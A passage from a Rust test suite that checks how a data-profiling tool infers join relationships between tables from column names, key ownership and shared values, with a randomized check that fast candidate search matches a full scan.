            vec![rel_col("customer_id", "String", &["acme", "globex"])],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
    assert!(edges[0].evidence.iter().any(|e| e.contains("acme")));
    let tables = rel_tables(&[
        ("a", vec![rel_col("customer", "String", &["acme"])]),
        ("b", vec![rel_col("customer_id", "String", &["globex"])]),
    ]);
    // Without the overlap this unmarked weak name falls under the
    // threshold (0.44), so compare against the unthresholded edge.
    let without = detect_relationships_scored(&tables, true);
    assert_eq!(without.len(), 1);
    assert!(edges[0].probability > without[0].probability + 0.1);
}

#[test]
fn relationships_coincidental_overlap_without_name_signal_is_no_edge() {
    // Both columns contain `1` in tiny samples, but the names are
    // unrelated and `i64` is a generic domain - coincidence, not a
    // join. This is the disclosed conservative miss, and it is
    // intentional: a false edge is worse than a missing one.
    let tables = rel_tables(&[
        ("a", vec![rel_col("quantity", "i64", &["1", "2"])]),
        ("b", vec![rel_col("attempt", "i64", &["1", "3"])]),
    ]);
    assert!(detect_relationships(&tables).is_empty());
}

#[test]
fn relationships_no_fk_through_single_underscore_table_segment() {
    // `order_items.id` must NOT claim every `item_id` elsewhere: the
    // `__`-segment fallback is for `--combine` qualification only, and
    // a raw single-underscore table takes no fallback at all. The real
    // `items.id` still matches normally.
    let tables = rel_tables(&[
        ("order_items", vec![rel_col("id", "i64", &["7"])]),
        ("shipments", vec![rel_col("item_id", "i64", &["7"])]),
        ("items", vec![rel_col("id", "i64", &["7"])]),
    ]);
    let edges = detect_relationships(&tables);
    // shipments.item_id <-> items.id (exact-name rule also links the
    // two same-named id columns; the fk edge is the stem match).
    assert!(edges.iter().any(|e| {
        (&e.from_table == "shipments" || &e.to_table == "shipments")
            && (&e.from_table == "items" || &e.to_table == "items")
    }));
    assert!(!edges.iter().any(|e| {
        (&e.from_table == "shipments" || &e.to_table == "shipments")
            && (&e.from_table == "order_items" || &e.to_table == "order_items")
    }));
}

#[test]
fn duplicate_schema_copies_link_as_a_star_not_a_clique() {
    // 200 copies of one two-column schema: every copy links to the
    // first by name only. A clique would be 19,900 table pairs.
    let owned: Vec<(String, Vec<ColumnProfile>)> = (0..200)
        .map(|i| {
            (
                format!("t{i:03}"),
                vec![
                    rel_col("doc_id", "i64", &["1", "2"]),
                    rel_col("text", "String", &["x"]),
                ],
            )
        })
        .collect();
    let refs: Vec<(&str, Vec<ColumnProfile>)> =
        owned.iter().map(|(n, c)| (n.as_str(), c.clone())).collect();
    let tables = rel_tables(&refs);
    let edges = detect_relationships(&tables);
    assert!(!edges.is_empty());
    assert!(edges.iter().all(|e| e.from_table == "t000"));
    assert!(
        edges
            .iter()
            .all(|e| e.context == EdgeContext::DuplicateSchema)
    );
    let partners: std::collections::BTreeSet<&str> =
        edges.iter().map(|e| e.to_table.as_str()).collect();
    assert_eq!(partners.len(), 199);
    assert_eq!(similar_tables(&tables).len(), 199);
}

#[test]
fn relationships_output_order_is_deterministic() {
    // From/to assignment follows (table, column) sort order, and the
    // edge list itself is sorted, so profiling order cannot leak into
    // the output.
    let tables = rel_tables(&[
        ("zeta", vec![rel_col("id", "i64", &["1"])]),
        ("alpha", vec![rel_col("id", "i64", &["1"])]),
        ("mid", vec![rel_col("id", "i64", &["1"])]),
    ]);
    let edges = detect_relationships(&tables);
    // Three copies of one schema form a star on the first by name:
    // alpha-mid and alpha-zeta, never mid-zeta.
    assert_eq!(edges.len(), 2);
    assert!(edges.iter().all(|e| e.from_table == "alpha"));
    let keys: Vec<(&str, &str, &str, &str)> = edges
        .iter()
        .map(|e| {
            (
                e.from_table.as_str(),
                e.from_column.as_str(),
                e.to_table.as_str(),
                e.to_column.as_str(),
            )
        })
        .collect();
    let mut sorted = keys.clone();
    sorted.sort();
    assert_eq!(keys, sorted);
    assert!(keys.iter().all(|(ft, fc, tt, tc)| (ft, fc) <= (tt, tc)));
}

#[test]
fn relationships_singular_forms_cover_s_es_ies_and_irregulars() {
    assert!(same_noun("categories", "category"));
    assert!(same_noun("boxes", "box"));
    assert!(same_noun("caches", "cache"));
    assert!(same_noun("users", "user"));
    assert!(same_noun("people", "person"));
    assert!(same_noun("order_items", "order_item"));
    // `-ss` and short words keep every letter.
    assert!(!same_noun("class", "clas"));
    assert!(!same_noun("bus", "bu"));
    assert!(!same_noun("orders", "order_items"));
}

#[test]
fn relationships_surrogate_ids_do_not_link_unrelated_tables() {
    // Every table has its own `id`; two of them sharing the name (and,
    // for integers, inevitably the values 1, 2, 3) is not a join.
    for (ideal, a, b) in [("i64", "1", "1"), ("UUID", "aaa", "bbb")] {
        let tables = rel_tables(&[
            (
                "users",
                vec![
                    rel_col("id", ideal, &[a]),
                    rel_col("name", "String", &["x"]),
                ],
            ),
            (
                "orders",
                vec![
                    rel_col("id", ideal, &[b]),
                    rel_col("total", "f64", &["1.5"]),
                ],
            ),
        ]);
        assert!(
            detect_relationships(&tables).is_empty(),
            "unexpected edge for {ideal} ids"
        );
    }
    // Pandas' nameless index column is the same shape.
    let tables = rel_tables(&[
        (
            "a",
            vec![
                rel_col("Unnamed: 0", "i64", &["0"]),
                rel_col("x", "String", &["p"]),
            ],
        ),
        (
            "b",
            vec![
                rel_col("Unnamed: 0", "i64", &["0"]),
                rel_col("y", "String", &["q"]),
            ],
        ),
    ]);
    assert!(detect_relationships(&tables).is_empty());
}

#[test]
fn relationships_shared_uuid_primary_key_is_a_one_to_one_link() {
    // The one surrogate-id case that is evidence: an identifier domain
    // whose observed values coincide (an extension table keyed by its
    // parent's UUID). UUIDs do not collide by accident.
    let tables = rel_tables(&[
        (
            "users",
            vec![
                rel_col("id", "UUID", &["aaa", "bbb"]),
                rel_col("name", "String", &["x"]),
            ],
        ),
        (
            "user_settings",
            vec![
                rel_col("id", "UUID", &["bbb"]),
                rel_col("theme", "String", &["dark"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].confidence, Confidence::Probable);
    assert!(edges[0].reason.contains("shared primary key"));
}

#[test]
fn relationships_attribute_columns_bridge_only_duplicate_schemas() {
    // `amount`, `active`, `created_at` in two different schemas: shared
    // attributes, not join keys - no edge.
    let attrs = || {
        vec![
            rel_col("amount", "f64", &["1.5"]),
            rel_col("active", "bool", &["true"]),
            rel_col("created_at", "NaiveDate / DateTime", &["2024-01-01"]),
        ]
    };
    let mut a = attrs();
    a.push(rel_col("sku", "String", &["s1"]));
    a.push(rel_col("color", "String", &["red"]));
    let mut b = attrs();
    b.push(rel_col("vendor", "String", &["v1"]));
    b.push(rel_col("region", "String", &["north"]));
    let tables = rel_tables(&[("products", a), ("vendors", b)]);
    assert!(detect_relationships(&tables).is_empty());
    // Two copies of one schema still line up column for column.
    let tables = rel_tables(&[("v1", attrs()), ("v2", attrs())]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 3);
    assert!(
        edges
            .iter()
            .all(|e| e.context == EdgeContext::DuplicateSchema)
    );
}

#[test]
fn relationships_fk_pattern_handles_plurals_and_warehouse_prefixes() {
    let cases = [
        ("categories", "products", "category_id"),
        ("dim_customer", "fact_sales", "customer_id"),
        ("people", "orders", "person_id"),
        ("boxes", "shipments", "box_id"),
    ];
    for (owner, other, fk_col) in cases {
        let tables = rel_tables(&[
            (owner, vec![rel_col("id", "i64", &["7"])]),
            (other, vec![rel_col(fk_col, "i64", &["7"])]),
        ]);
        let edges = detect_relationships(&tables);
        assert_eq!(edges.len(), 1, "no edge for {owner} <- {other}.{fk_col}");
        let reference = edges[0].reference.as_ref().expect("fk edge is oriented");
        assert_eq!(reference.referenced_table, owner);
        assert_eq!(reference.referencing_column, fk_col);
    }
}

#[test]
fn relationships_exact_key_name_is_oriented_to_its_owner() {
    // `customers.customer_id` is named for its own table: it owns the
    // key, `orders.customer_id` references it.
    let tables = rel_tables(&[
        (
            "customers",
            vec![
                rel_col("customer_id", "String", &["C-1"]),
                rel_col("name", "String", &["a"]),
            ],
        ),
        (
            "orders",
            vec![
                rel_col("customer_id", "String", &["C-1"]),
                rel_col("total", "f64", &["1.0"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    let reference = edges[0].reference.as_ref().expect("owned key is oriented");
    assert_eq!(reference.referenced_table, "customers");
    assert_eq!(reference.referencing_table, "orders");
    assert!(edges[0].evidence.iter().any(|e| e.contains("owns the key")));
    // Neither side owning it (or both) is left undirected, never guessed.
    let tables = rel_tables(&[
        ("orders", vec![rel_col("customer_id", "String", &["C-1"])]),
        (
            "invoices",
            vec![
                rel_col("customer_id", "String", &["C-1"]),
                rel_col("n", "i64", &["1"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert!(edges[0].reference.is_none());
}

#[test]
fn relationships_star_schema_siblings_read_shared_reference() {
    // Three fact tables all carry `customer_id`, which `customers`
    // owns. The spokes stay bridges; the three sibling links (a
    // triangle without the hub) are derived through it.
    let spoke = |own: &str| {
        vec![
            rel_col("customer_id", "String", &["C-1"]),
            rel_col(own, "i64", &["1"]),
        ]
    };
    let tables = rel_tables(&[
        (
            "customers",
            vec![
                rel_col("customer_id", "String", &["C-1"]),
                rel_col("name", "String", &["a"]),
            ],
        ),
        ("orders", spoke("order_no")),
        ("invoices", spoke("invoice_no")),
        ("tickets", spoke("ticket_no")),
    ]);
    let graph = build_table_graph(&tables);
    let shared: Vec<&Relationship> = graph
        .relationships
        .iter()
        .filter(|e| e.context == EdgeContext::SharedReference)
        .collect();
    assert_eq!(shared.len(), 3);
    assert!(shared.iter().all(|e| {
        e.from_table != "customers"
            && e.to_table != "customers"
            && e.evidence.iter().any(|x| x.contains("\"customers\""))
    }));
    assert_eq!(bridge_degree(&graph, "customers"), 3);
    for t in ["orders", "invoices", "tickets"] {
        assert_eq!(bridge_degree(&graph, t), 1, "{t}");
        assert_eq!(shared_reference_degree(&graph, t), 2, "{t}");
    }
    assert_eq!(
        community_label(&graph, "orders", &tables),
        "customers-centered"
    );
    // The direct sibling hop is still a real join `path` can take.
    let hops = shortest_path(&graph, "orders", "tickets").expect("connected");
    assert_eq!(hops.len(), 1);
}

#[test]
fn relationships_bm25_idf_matches_the_lucene_form() {
    // ln(1 + (n - df + 0.5) / (df + 0.5)), checked by hand.
    assert!((bm25_idf(10, 1) - (1.0f64 + 9.5 / 1.5).ln()).abs() < 1e-12);
    assert!((bm25_idf(10, 10) - (1.0f64 + 0.5 / 10.5).ln()).abs() < 1e-12);
    // Rarer always weighs more, and nothing ever goes negative.
    assert!(bm25_idf(100, 2) > bm25_idf(100, 50));
    assert!(bm25_idf(3, 3) > 0.0);
}

#[test]
fn relationships_key_markers_and_owner_stems() {
    for name in [
        "customer_id",
        "country_code",
        "order_no",
        "cid",
        "sku",
        "id",
    ] {
        assert!(has_key_marker(name), "{name}");
    }
    for name in ["city", "phone_number", "name", "id_card", "paid_date"] {
        assert!(!has_key_marker(name), "{name}");
    }
    assert!(owns_key("customers", "customer_id"));
    assert!(owns_key("state", "state_name"));
    assert!(owns_key("grapes", "grape"));
    assert!(owns_key("invoices", "invoice_number"));
    assert!(owns_key("Dorm", "dormid"));
    assert!(!owns_key("orders", "customer_id"));
    // `paid` never sheds its `id` into an entity called `pa`.
    assert!(!owns_key("pa", "paid"));
}

#[test]
fn relationships_attribute_names_need_key_evidence_to_bridge() {
    // Chinook's Customer/Employee share address, phone, email and
    // name columns: attributes of two different entities, not joins.
    let person = |key: &str| {
        vec![
            rel_col(key, "i64", &["1"]),
            rel_col("city", "String", &["Paris"]),
            rel_col("phone", "String", &["555-0100"]),
            rel_col("email", "Email", &["a@example.com"]),
        ]
    };
    let tables = rel_tables(&[
        ("customer", person("customer_id")),
        ("employee", person("employee_id")),
    ]);
    let edges = detect_relationships(&tables);
    assert!(
        edges.iter().all(|e| e.from_column != "phone"),
        "{:?}",
        edges.iter().map(|e| &e.reason).collect::<Vec<_>>()
    );
    // city and email are shared by both, but with shared values they
    // still need an owner or a key name: city has neither. Email is an
    // identifier domain, so a shared address makes it a candidate - but
    // an exact name nobody owns and nobody leads with was a real join
    // only 6 times in 32 on the benchmark, so the probability model
    // drops it too.
    assert!(edges.iter().all(|e| e.from_column != "city"));
    assert!(edges.iter().all(|e| e.from_column != "email"));
    let scored = detect_relationships_scored(&tables, true);
    let email = rel_edge(&scored, "customer", "email");
    assert!(email.probability < FS_THRESHOLD, "{}", email.probability);
    // A natural key the table is named for bridges without a marker.
    let tables = rel_tables(&[
        ("state", vec![rel_col("state_name", "String", &["Ohio"])]),
        (
            "city",
            vec![
                rel_col("city_name", "String", &["Akron"]),
                rel_col("state_name", "String", &["Ohio"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    let e = rel_edge(&edges, "state", "state_name");
    let r = e.reference.as_ref().expect("state owns state_name");
    assert_eq!(r.referenced_table, "state");
    assert_eq!(r.referencing_table, "city");
}

#[test]
fn relationships_role_prefixed_keys_resolve_to_their_owner() {
    // sakila: store.manager_staff_id -> staff.staff_id, and a role
    // prefix on the bare-id pattern: `parent_user_id` -> users.id.
    let tables = rel_tables(&[
        (
            "staff",
            vec![
                rel_col("staff_id", "i64", &["1"]),
                rel_col("first_name", "String", &["Mike"]),
            ],
        ),
        (
            "store",
            vec![
                rel_col("store_id", "i64", &["1"]),
                rel_col("manager_staff_id", "i64", &["1"]),
            ],
        ),
        ("users", vec![rel_col("id", "i64", &["7"])]),
        ("teams", vec![rel_col("parent_user_id", "i64", &["7"])]),
    ]);
    let edges = detect_relationships(&tables);
    let e = rel_edge(&edges, "store", "manager_staff_id");
    let r = e.reference.as_ref().expect("oriented");
    assert_eq!(
        (r.referenced_table.as_str(), r.referenced_column.as_str()),
        ("staff", "staff_id")
    );
    assert!(e.evidence.iter().any(|x| x.contains("role-prefixed")));
    let e = rel_edge(&edges, "teams", "parent_user_id");
    let r = e.reference.as_ref().expect("oriented");
    assert_eq!(r.referenced_table, "users");
    assert!(e.evidence.iter().any(|x| x.contains("role prefix")));
}

#[test]
fn relationships_a_tables_own_key_is_not_a_role_reference() {
    // `person_address_id` is People_Addresses' own key, which merely
    // ends with `address_id` - not a reference to Addresses.
    let tables = rel_tables(&[
        ("addresses", vec![rel_col("address_id", "i64", &["1"])]),
        (
            "people_addresses",
            vec![
                rel_col("person_address_id", "i64", &["1"]),
                rel_col("address_id", "i64", &["1"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(
        edges.len(),
        1,
        "{:?}",
        edges.iter().map(|e| &e.reason).collect::<Vec<_>>()
    );
    assert_eq!(edges[0].from_column, "address_id");
}

#[test]
fn relationships_first_column_owns_an_unnamed_key() {
    // No table is named for `apt_id`, but only `apartments` leads with
    // it - where schemas keep their own primary key.
    let tables = rel_tables(&[
        (
            "apartments",
            vec![
                rel_col("apt_id", "i64", &["1"]),
                rel_col("rooms", "i64", &["3"]),
            ],
        ),
        (
            "bookings",
            vec![
                rel_col("booking_id", "i64", &["9"]),
                rel_col("apt_id", "i64", &["1"]),
            ],
        ),
    ]);
    let edges = detect_relationships(&tables);
    let e = rel_edge(&edges, "bookings", "apt_id");
    assert_eq!(e.reference.as_ref().unwrap().referenced_table, "apartments");
    assert!(e.evidence.iter().any(|x| x.contains("first column")));
}

#[test]
fn relationships_unowned_key_in_many_tables_is_a_shared_key() {
    // `league_id` in four tables, no `league` table and nobody leading
    // with it: every pair joins, but none references another.
    let fact = |own: &str| {
        vec![
            rel_col(own, "i64", &["1"]),
            rel_col("league_id", "String", &["AL"]),
        ]
    };
    let tables = rel_tables(&[
        ("batting", fact("batting_id")),
        ("pitching", fact("pitching_id")),
        ("fielding", fact("fielding_id")),
        ("salary", fact("salary_id")),
    ]);
    let graph = build_table_graph(&tables);
    let league: Vec<&Relationship> = graph
        .relationships
        .iter()
        .filter(|e| e.from_column == "league_id")
        .collect();
    assert_eq!(league.len(), 6);
    assert!(
        league
            .iter()
            .all(|e| e.context == EdgeContext::SharedReference
                && e.evidence.iter().any(|x| x.contains("appears in 4 tables")))
    );
    assert_eq!(bridge_degree(&graph, "batting"), 0);
    assert!(shortest_path(&graph, "batting", "salary").is_some());
    // Two tables sharing it is simply their relationship: a bridge -
    // here where both lead with it (an exact name in neither table's
    // key position is too weak on its own to keep).
    let lead = |own: &str| {
        vec![
            rel_col("league_id", "String", &["AL"]),
            rel_col(own, "i64", &["1"]),
        ]
    };
    let tables = rel_tables(&[
        ("batting", lead("batting_id")),
        ("salary", lead("salary_id")),
    ]);
    let edges = detect_relationships(&tables);
    assert_eq!(edges.len(), 1);
    assert_eq!(edges[0].context, EdgeContext::Bridge);
}

#[test]
fn relationships_common_values_promote_nothing_and_score_lower() {
    // `1` sits in most columns with samples: sharing it measures
    // nothing, so `customer` beside `customer_id` stays inferred (and, with no
    // key marker on `customer`, under the threshold: compared unthresholded).
    // A value only these two columns hold does promote.
    let filler = |name: &str| vec![rel_col(name, "i64", &["1"])];
    let tables = rel_tables(&[
        ("a", vec![rel_col("customer", "i64", &["1"])]),
        ("b", vec![rel_col("customer_id", "i64", &["1"])]),
        ("c", filler("x_qty")),
        ("d", filler("y_qty")),
        ("e", filler("z_qty")),
    ]);
    let edges = detect_relationships_scored(&tables, true);
    let e = rel_edge(&edges, "a", "customer");
    assert_eq!(e.confidence, Confidence::Probable);
    assert!(e.evidence.iter().any(|x| x.contains("weak evidence")));
    let tables = rel_tables(&[
        ("a", vec![rel_col("customer", "i64", &["90417"])]),
        ("b", vec![rel_col("customer_id", "i64", &["90417"])]),
        ("c", filler("x_qty")),
        ("d", filler("y_qty")),
        ("e", filler("z_qty")),
    ]);
    let rare = detect_relationships_scored(&tables, true);
    let r = rel_edge(&rare, "a", "customer");
    assert_eq!(r.confidence, Confidence::Probable);
    // The rarer shared value scores higher on the same names.
    assert!(r.score > e.score, "{} vs {}", r.score, e.score);
}

#[test]
fn relationships_score_ranks_a_specific_key_above_a_ubiquitous_one() {
    // `promo_code` is in two tables, `region_code` in all four: the
    // promo link is the more specific one.
    let t = |extra: Vec<ColumnProfile>| {
        let mut cols = vec![rel_col("region_code", "String", &[])];
        cols.extend(extra);
        cols
    };
    let tables = rel_tables(&[
        ("promos", t(vec![rel_col("promo_code", "String", &[])])),
        ("orders", t(vec![rel_col("promo_code", "String", &[])])),
        ("stores", t(vec![])),
        ("staff", t(vec![])),
    ]);
    let edges = detect_relationships(&tables);
    let promo = edges
        .iter()
        .find(|e| e.from_column == "promo_code")
        .unwrap();
    let region = edges
        .iter()
        .find(|e| {
            e.from_column == "region_code" && e.from_table == "orders" && e.to_table == "promos"
        })
        .unwrap();
    assert!(
        promo.score > region.score,
        "{} vs {}",
        promo.score,
        region.score
    );
}

/// Tables drawn from small pools of the names, types and values the
/// candidate rules care about: bare keys, foreign keys with and without
/// role prefixes, plurals and warehouse decoration, identifier domains,
/// integer ids that do and do not abbreviate a table, unique and
/// repeating values (so sketches contain each other), copies of one
/// schema, and declared keys.
fn random_relationship_tables(seed: u64) -> BTreeMap<String, Vec<ColumnProfile>> {
    let mut state = seed.wrapping_mul(0x9E37_79B9_7F4A_7C15) | 1;
    let mut next = move |n: usize| {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        (state % n as u64) as usize
    };
    const TABLES: [&str; 12] = [
        "customers",
        "customer",
        "dim_customer",
        "orders",
        "stg_orders",
        "order_items",
        "shippers",
        "staff",
        "people",
        "a__customers",
        "b__customers",
        "categories",
    ];
    const NAMES: [&str; 26] = [
        "id",
        "uuid",
        "customer_id",
        "customerId",
        "customer",
        "customer_uuid",
        "parent_customer_id",
        "manager_staff_id",
        "staff_id",
        "order_id",
        "ship_via",
        "shipper_id",
        "category_id",
        "person_id",
        "email",
        "contact_email",
        "owner_uuid",
        "country_code",
        "name",
        "amount",
        "active",
        "code",
        "sku",
        "state_name",
        "region",
        "Unnamed: 0",
    ];
    const TYPES: [&str; 8] = [
        "i64",
        "i64",
        "String",
        "String",
        "UUID",
        "Email",
        "enum / category",
        "f64",
    ];
    let mut tables = BTreeMap::new();
    let n_tables = 3 + next(8);
    let mut schemas: Vec<Vec<(usize, usize, usize)>> = Vec::new();
    for _ in 0..n_tables {
        let name = TABLES[next(TABLES.len())].to_string();
        let name = if tables.contains_key(&name) {
            format!("{name}_{}", next(1000))
        } else {
            name
        };
        // Now and then a table copies an earlier one's schema.
        let shape: Vec<(usize, usize, usize)> = if !schemas.is_empty() && next(6) == 0 {
            schemas[next(schemas.len())].clone()
        } else {
            (0..1 + next(5))
                .map(|_| (next(NAMES.len()), next(TYPES.len()), next(5)))
                .collect()
        };
        schemas.push(shape.clone());
        let mut cols: Vec<ColumnProfile> = Vec::new();
        for (n, t, v) in shape {
            // Column names repeat inside a table now and then, as a
            // header with duplicate names does.
            let values: Vec<String> = match (TYPES[t], v) {
                ("UUID", _) => (0..1 + next(3))
                    .map(|_| format!("00000000-0000-0000-0000-00000000000{}", next(4)))
                    .collect(),
                ("Email", _) => (0..1 + next(3))
                    .map(|_| format!("u{}@example.org", next(4)))
                    .collect(),
                (_, 0) => (1..=1 + next(150)).map(|i| i.to_string()).collect(),
                (_, 1) => (0..3 + next(60)).map(|i| format!("AC-{:04}", i)).collect(),
                (_, 2) => (0..40).map(|_| format!("AC-{:04}", next(6))).collect(),
                (_, 3) => (0..200).map(|_| format!("AC-{:04}", next(300))).collect(),
                _ => Vec::new(),
            };
            let values = if TYPES[t] == "i64" && v == 4 {
                // Repeating ids drawn from a range: a foreign key's shape.
                (0..60).map(|_| (1 + next(40)).to_string()).collect()
            } else if TYPES[t] == "i64" && v >= 1 {
                (1..=1 + next(150)).map(|i| i.to_string()).collect()
            } else if TYPES[t] == "f64" || TYPES[t] == "enum / category" {
                (0..3).map(|i| format!("{i}.5")).collect()
            } else {
                values
            };
            let mut col = sketched(NAMES[n], TYPES[t], &values);
            if values.is_empty() {
                col.value_sketch = None;
            }
            cols.push(col);
        }
        tables.insert(name, cols);
    }
    // A few declared keys between existing columns.
    let names: Vec<String> = tables.keys().cloned().collect();
    for _ in 0..next(3) {
        let (from, to) = (&names[next(names.len())], &names[next(names.len())]);
        if from == to {
            continue;
        }
        let target_cols = tables[to].clone();
        if target_cols.is_empty() {
            continue;
        }
        let target = target_cols[next(target_cols.len())].name.clone();
        let cols = tables.get_mut(from).unwrap();
        let i = next(cols.len().max(1)).min(cols.len().saturating_sub(1));
        if let Some(c) = cols.get_mut(i) {
            c.references.push(ColumnRef {
                table: to.clone(),
                column: target,
                composite: Vec::new(),
            });
        }
    }
    tables
}

fn relationship_fingerprint(edges: &[Relationship]) -> Vec<String> {
    edges
        .iter()
        .map(|e| {
            format!(
                "{}.{}|{}.{}|{:?}|{:?}|{}|{:.6}|{:.3}|{:?}|{}",
                e.from_table,
                e.from_column,
                e.to_table,
                e.to_column,
                e.confidence,
                e.context,
                e.reference.as_ref().map_or(String::new(), |r| format!(
                    "{}.{}>{}.{}",
                    r.referencing_table,
                    r.referencing_column,
                    r.referenced_table,
                    r.referenced_column
                )),
                e.probability,
                e.score,
                e.evidence,
                e.reason
            )
        })
        .collect()
}

fn assert_candidates_match_a_scan(tables: &BTreeMap<String, Vec<ColumnProfile>>) -> usize {
    let fast = detect_relationships_with(tables, true, false);
    let scan = detect_relationships_with(tables, true, true);
    assert_eq!(
        relationship_fingerprint(&fast),
        relationship_fingerprint(&scan)
    );
    scan.len()
}

#[test]
fn candidates_find_a_value_join_whose_first_hashes_all_miss() {
    // `ref_code` holds `key_code`'s values plus three that sort before
    // every one of them: its first three hashes are not in the key,
    // yet 125 of its 128 are, so it is still inside (95% or more).
    let key: Vec<String> = (0..1000).map(|i| format!("K{i:05}")).collect();
    let key_sketch = {
        let mut s = ValueSketch::default();
        for v in &key {
            s.push(v);
        }
        s
    };
    let mut extras: Vec<(u32, String)> = (0..40_000)
        .map(|i| format!("X{i:05}"))
        .map(|v| {
            let mut s = ValueSketch::default();
            s.push(&v);
            (s.hashes[0], v)
        })
        .collect();
    extras.sort();
    let mut values = key.clone();
    values.extend(extras.iter().take(3).map(|(_, v)| v.clone()));
    let repeated: Vec<String> = values.iter().chain(values.iter()).cloned().collect();
    let mut referencing = sketched("legacy_ref", "String", &repeated);
    referencing.sample_values.clear();
    let mut owner = sketched("key_code", "String", &key);
    owner.sample_values.clear();
    assert!(key_sketch.looks_unique());
    let tables = rel_tables(&[
        ("zeta", vec![rel_col("filler", "i64", &[]), referencing]),
        ("alpha", vec![owner]),
    ]);
    let n = assert_candidates_match_a_scan(&tables);
    assert!(n >= 1, "the join was not found at all");
}

#[test]
fn candidates_find_an_integer_join_through_an_abbreviated_table_name() {
    let ids: Vec<String> = (1..=60).map(|i| i.to_string()).collect();
    let repeating: Vec<String> = (0..120).map(|i| (1 + i % 40).to_string()).collect();
    let tables = rel_tables(&[
        ("shippers", vec![sketched("code", "i64", &ids)]),
        ("orders", vec![sketched("ship_via", "i64", &repeating)]),
        ("noise", vec![sketched("total", "i64", &repeating)]),
    ]);
    let n = assert_candidates_match_a_scan(&tables);
    assert!(n >= 1, "the join was not found at all");
    // The other way round: the column's head is the longer word
    // (`orders_ref` against a table called `ord`).
    let tables = rel_tables(&[
        ("ord", vec![sketched("code", "i64", &ids)]),
        ("lines", vec![sketched("orders_ref", "i64", &repeating)]),
    ]);
    let n = assert_candidates_match_a_scan(&tables);
    assert!(n >= 1, "the join was not found at all");
}

/// A key name held by more tables than `MAX_NAME_GROUP` is a convention,
/// not a join: it pairs only with the table that owns it, the pairs stay
/// linear in the table count, and the caller is told.
#[test]
fn a_key_name_held_by_too_many_tables_pairs_only_with_its_owner() {
    let ids: Vec<String> = (1..=30).map(|i| i.to_string()).collect();
    let many = knowledge_graph::MAX_NAME_GROUP + 88;
    let mut specs: Vec<(String, Vec<ColumnProfile>)> = (0..many)
        .map(|i| {
            (
                format!("fact_{i:04}"),
                vec![
                    sketched("customer_id", "i64", &ids),
                    rel_col(&format!("measure_{i}"), "f64", &[]),
                ],
            )
        })
        .collect();
    specs.push((
        "customers".to_string(),
        vec![sketched("customer_id", "i64", &ids)],
    ));
    let tables: BTreeMap<String, Vec<ColumnProfile>> = specs.into_iter().collect();
    let tables_vec: Vec<(&String, &Vec<ColumnProfile>)> = tables.iter().collect();
    let idx = LinkIndex::build(&tables);
    let (pairs, skipped) = relationship_candidates(&tables_vec, &idx);
    assert_eq!(skipped, 1, "one over-large name was left to its owner");
    // Every fact table pairs with the owner; none pairs with another.
    assert_eq!(pairs.len(), many);
    let owner = tables_vec
        .iter()
        .position(|(n, _)| *n == "customers")
        .unwrap();
    assert!(pairs.iter().all(|(a, b)| a.0 == owner || b.0 == owner));
    // Below the bound, nothing is skipped.
    let few: BTreeMap<String, Vec<ColumnProfile>> = tables
        .iter()
        .take(40)
        .map(|(k, v)| (k.clone(), v.clone()))
        .collect();
    let few_vec: Vec<(&String, &Vec<ColumnProfile>)> = few.iter().collect();
    let (pairs, skipped) = relationship_candidates(&few_vec, &LinkIndex::build(&few));
    assert_eq!(skipped, 0);
    assert!(pairs.len() >= 40 * 39 / 2 - 40, "{}", pairs.len());
}

#[test]
fn relationship_candidates_miss_no_edge_a_scan_of_every_pair_finds() {
    let mut edges_seen = 0;
    for seed in 1..=600u64 {
        let tables = random_relationship_tables(seed);
        for keep_all in [false, true] {
            let fast = detect_relationships_with(&tables, keep_all, false);
            let scan = detect_relationships_with(&tables, keep_all, true);
            edges_seen += scan.len();
            assert_eq!(
                relationship_fingerprint(&fast),
                relationship_fingerprint(&scan),
                "seed {seed}, keep_all {keep_all}"
            );
        }
    }
    // The generator has to produce edges of every sort, or agreeing
    // proves nothing.
    assert!(edges_seen > 3_000, "only {edges_seen} edges");
}

#[test]
fn relationships_edge_finder_locates_either_endpoint() {
    let tables = rel_tables(&[
        ("users", vec![rel_col("id", "i64", &["1"])]),
        ("orders", vec![rel_col("user_id", "i64", &["1"])]),
    ]);
    let edges = detect_relationships(&tables);
    let e = rel_edge(&edges, "users", "id");
    assert_eq!(e.confidence, Confidence::Probable);
    // Same edge found from the other endpoint.
    assert!(std::ptr::eq(e, rel_edge(&edges, "orders", "user_id")));
}
